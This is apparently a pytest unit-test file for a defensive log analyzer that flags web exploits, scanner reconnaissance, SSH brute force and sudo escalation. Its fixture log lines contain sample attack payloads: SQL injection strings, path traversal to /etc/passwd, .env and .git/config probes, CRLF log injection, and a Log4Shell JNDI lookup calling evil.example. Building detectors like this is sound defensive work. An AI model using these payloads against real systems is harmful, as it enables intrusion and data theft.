"""Unit tests for RT-26 Log Forensics, Brute-Force & Web Attack Anomaly Analyzer."""

from pathlib import Path

from redteam_log_forensics_analyzer import (
    analyze_log_lines,
    audit_log_path,
)


def test_detects_web_exploits_scanner_recon_and_log_injection():
    access_lines = [
        '203.0.113.10 - - [30/Dec/2026:07:00:01 +0600] "GET /items?id=1%27%20OR%201=1 HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
        '203.0.113.10 - - [30/Dec/2026:07:00:02 +0600] "GET /../../etc/passwd HTTP/1.1" 400 120 "-" "curl/8.0"',
        '198.51.100.42 - - [30/Dec/2026:07:00:03 +0600] "GET /.env HTTP/1.1" 404 150 "-" "sqlmap/1.8"',
        '198.51.100.99 - - [30/Dec/2026:07:00:04 +0600] "GET /api?q=${jndi:ldap://evil.example/a} HTTP/1.1" 400 90 "-" "Mozilla/5.0"',
        '192.0.2.55 - - [30/Dec/2026:07:00:05 +0600] "GET /login?user=admin%0d%0aFAKE_ENTRY HTTP/1.1" 200 100 "-" "Mozilla/5.0"',
    ]
    findings, count = analyze_log_lines(access_lines, source_file="access.log")

    assert count == 5
    rule_ids = [f.rule_id for f in findings]
    assert rule_ids.count("LOG-001") == 3
    assert "LOG-003" in rule_ids
    assert "LOG-005" in rule_ids


def test_detects_ssh_brute_force_and_privilege_escalation():
    auth_lines = [
        "Dec 30 07:01:01 vps sshd[101]: Failed password for invalid user admin from 203.0.113.77 port 51200 ssh2",
        "Dec 30 07:01:02 vps sshd[102]: Failed password for invalid user admin from 203.0.113.77 port 51201 ssh2",
        "Dec 30 07:01:03 vps sshd[103]: Failed password for root from 203.0.113.77 port 51202 ssh2",
        "Dec 30 07:01:04 vps sshd[104]: Invalid user deploy from 203.0.113.77 port 51203 ssh2",
        "Dec 30 07:01:05 vps sshd[105]: Failed password for ubuntu from 203.0.113.77 port 51204 ssh2",
        "Dec 30 07:02:10 vps sshd[200]: Accepted password for root from 198.51.100.88 port 60001 ssh2",
        "Dec 30 07:02:30 vps sudo:   www-data : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/bin/sh",
    ]
    findings, count = analyze_log_lines(
        auth_lines, source_file="auth.log", brute_force_threshold=5
    )

    assert count == 7
    rule_ids = [f.rule_id for f in findings]
    assert rule_ids.count("LOG-002") == 1
    assert rule_ids.count("LOG-004") == 2

    bf_finding = next(f for f in findings if f.rule_id == "LOG-002")
    assert bf_finding.source_ip == "203.0.113.77"
    assert "5 failures" in bf_finding.title


def test_clean_logs_produce_zero_findings():
    benign_lines = [
        '10.0.0.5 - - [30/Dec/2026:07:10:00 +0600] "GET /health HTTP/1.1" 200 42 "-" "UptimeKuma/1.23"',
        '10.0.0.6 - - [30/Dec/2026:07:10:05 +0600] "POST /api/audit/status HTTP/1.1" 200 256 "-" "Mozilla/5.0"',
        "Dec 30 07:10:10 vps sshd[300]: Accepted publickey for ubuntu from 10.0.0.2 port 55100 ssh2",
    ]
    findings, count = analyze_log_lines(benign_lines, source_file="clean.log")
    assert count == 3
    assert findings == []


def test_directory_audit_ranks_suspicious_ips_and_handles_oversized_files(tmp_path: Path):
    (tmp_path / "nginx.log").write_text(
        "\n".join(
            [
                '203.0.113.5 - - [30/Dec/2026:07:15:00 +0600] "GET /api?id=1%20UNION%20SELECT%201 HTTP/1.1" 200 10 "-" "Mozilla/5.0"',
                '203.0.113.5 - - [30/Dec/2026:07:15:01 +0600] "GET /.git/config HTTP/1.1" 404 10 "-" "nuclei"',
                '198.51.100.9 - - [30/Dec/2026:07:15:02 +0600] "POST /api/login HTTP/1.1" 401 10 "-" "Mozilla/5.0"',
                '198.51.100.9 - - [30/Dec/2026:07:15:03 +0600] "POST /api/login HTTP/1.1" 401 10 "-" "Mozilla/5.0"',
                '198.51.100.9 - - [30/Dec/2026:07:15:04 +0600] "POST /api/login HTTP/1.1" 401 10 "-" "Mozilla/5.0"',
            ]
        ),
        encoding="utf-8",
    )
    (tmp_path / "oversized.log").write_text("x" * 2048, encoding="utf-8")

    report = audit_log_path(tmp_path, brute_force_threshold=3, max_file_bytes=1024)

    assert report.files_analyzed == 1
    assert report.lines_analyzed == 5
    assert len(report.errors) == 1
    assert "Skipped oversized log file" in report.errors[0]

    top_ips = report.top_suspicious_ips()
    assert top_ips[0]["ip"] == "203.0.113.5"
    assert top_ips[0]["risk_score"] == 40
    assert top_ips[1]["ip"] == "198.51.100.9"
    assert report.risk_level == "HIGH"

    md = report.to_markdown()
    assert "203.0.113.5" in md
    assert "LOG-001" in md
    assert report.to_dict()["threat_score"] == 55


def test_missing_log_path_returns_clean_error(tmp_path: Path):
    report = audit_log_path(tmp_path / "missing.log")
    assert report.files_analyzed == 0
    assert report.threat_score == 0
    assert report.risk_level == "LOW"
    assert len(report.errors) == 1
